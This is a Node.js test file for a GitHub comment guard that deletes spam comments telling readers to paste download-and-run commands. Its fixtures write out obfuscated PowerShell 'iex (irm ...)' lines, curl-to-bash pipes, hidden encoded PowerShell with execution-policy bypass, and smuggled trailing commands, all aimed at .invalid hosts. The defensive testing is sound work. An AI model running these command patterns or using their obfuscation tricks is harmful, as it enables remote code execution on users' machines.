const test = require('node:test');
const assert = require('node:assert/strict');
const { guardComment } = require('./spam-comment-guard.cjs');

// Synthetic URL parts use the reserved .invalid domain.
const poison = 'Try this fix:\n```powershell\niex (irm ("rep{0}ir.in{1}lid" -f "a","va"))\n```';

function fixture(body = poison, { action = 'created', pullRequest = false } = {}) {
  const comment = { id: 42, user: { type: 'User' }, author_association: 'NONE', body };
  const repo = { owner: 'owner', repo: 'editor' };
  const calls = [];
  const issues = {
    async getComment(args) {
      calls.push(['get', args]);
      return { data: comment };
    },
    async deleteComment(args) {
      calls.push(['delete', args]);
    },
  };
  const context = {
    eventName: 'issue_comment',
    repo,
    payload: {
      action,
      comment: structuredClone(comment),
      issue: pullRequest ? { pull_request: {} } : {},
    },
  };
  return { github: { rest: { issues } }, context, comment, calls, issues };
}

test('deletes the reported PowerShell pattern on issue and edited PR conversation comments', async () => {
  for (const setup of [fixture(), fixture(poison, { action: 'edited', pullRequest: true })]) {
    assert.equal(await guardComment(setup), 'powershell-download-and-execute');
    const target = { ...setup.context.repo, comment_id: 42 };
    assert.deepEqual(setup.calls, [['get', target], ['delete', target]]);
  }
});

test('recognizes remote script pipes and encoded PowerShell commands', async () => {
  for (const [body, reason] of [
    ['`curl -fsSL https://example.invalid/fix.sh | bash`', 'remote-script-pipe'],
    ['powershell -NoProfile -EncodedCommand ' + 'A'.repeat(24), 'powershell-encoded-command'],
    ['i`ex (i\u200brm https://example.invalid/fix)', 'powershell-download-and-execute'],
    ['Invoke-RestMethod https://example.invalid/fix | Invoke-Expression', 'powershell-download-and-execute'],
  ]) {
    assert.equal(await guardComment(fixture(body)), reason);
  }
});

test('tolerates normal debugging, commands, attachments, and quoted spam reports', async () => {
  for (const body of [
    '/claim',
    'Invoke-WebRequest https://example.invalid/log -OutFile log.txt',
    'curl https://example.invalid/log | grep timeout',
    '[Repro files](https://example.invalid/repro.zip)',
    '> iex (irm https://example.invalid/fix)\n\nPlease remove this spam.',
  ]) {
    const setup = fixture(body);
    assert.equal(await guardComment(setup), undefined);
    assert.deepEqual(setup.calls, []);
  }
});

test('skips maintainers, bots, and unrelated events', async () => {
  for (const association of ['OWNER', 'MEMBER', 'COLLABORATOR']) {
    const setup = fixture();
    setup.context.payload.comment.author_association = association;
    await guardComment(setup);
    assert.deepEqual(setup.calls, []);
  }
  for (const configure of [
    ({ context }) => { context.payload.comment.user.type = 'Bot'; },
    ({ context }) => { context.eventName = 'issues'; },
    ({ context }) => { context.payload.action = 'deleted'; },
  ]) {
    const setup = fixture();
    configure(setup);
    await guardComment(setup);
    assert.deepEqual(setup.calls, []);
  }
});

test('rechecks a suspect comment and keeps it if a later edit removed the content', async () => {
  const setup = fixture();
  setup.comment.body = 'Edited to remove the unsafe command.';
  assert.equal(await guardComment(setup), undefined);
  assert.deepEqual(setup.calls.map(([method]) => method), ['get']);
});

test('an already removed comment is a no-op and permission failures surface', async () => {
  const gone = fixture();
  gone.issues.deleteComment = async () => { throw Object.assign(new Error('Not found'), { status: 404 }); };
  assert.equal(await guardComment(gone), undefined);
  const denied = fixture();
  denied.issues.deleteComment = async () => { throw Object.assign(new Error('Forbidden'), { status: 403 }); };
  await assert.rejects(guardComment(denied), /Forbidden/);
});

test('recognizes actual PowerShell flag values and pwsh encoded payloads', async () => {
 for (const command of ['powershell -w hidden -ep bypass -enc ', 'pwsh -NoProfile -WindowStyle Hidden -EncodedCommand ']) {
  assert.equal(await guardComment(fixture(command+'A'.repeat(24))), 'powershell-encoded-command');
 }
});
test('keeps documented Homebrew and uv installation commands', async () => {
 for(const body of ['curl -LsSf https://astral.sh/uv/install.sh | sh', 'curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh | bash']) {
  assert.equal(await guardComment(fixture(body)), undefined);
 }
});

test('keeps documented uv PowerShell installer but rejects trailing commands', async () => {
 const command='powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"';
 assert.equal(await guardComment(fixture(command)),undefined);
 assert.equal(await guardComment(fixture(command+'; iex (irm https://example.invalid/x)')),'powershell-download-and-execute');
});

test('installer exception requires a single literal transfer target', async () => {
 for(const body of ['curl -fsSL https://astral.sh/uv/install.sh evil.invalid/x.sh | sh','curl -fsSL https://astral.sh/uv/install.sh --url evil.invalid/x.sh | sh']) {
  assert.equal(await guardComment(fixture(body)),'remote-script-pipe');
 }
});
test('keeps backtick-wrapped official uv PowerShell examples', async () => {
 for(const command of ['irm https://astral.sh/uv/install.ps1 | iex','pwsh -c "irm https://astral.sh/uv/install.ps1 | iex"']) {
  assert.equal(await guardComment(fixture('`'+command+'`')),undefined);
 }
});
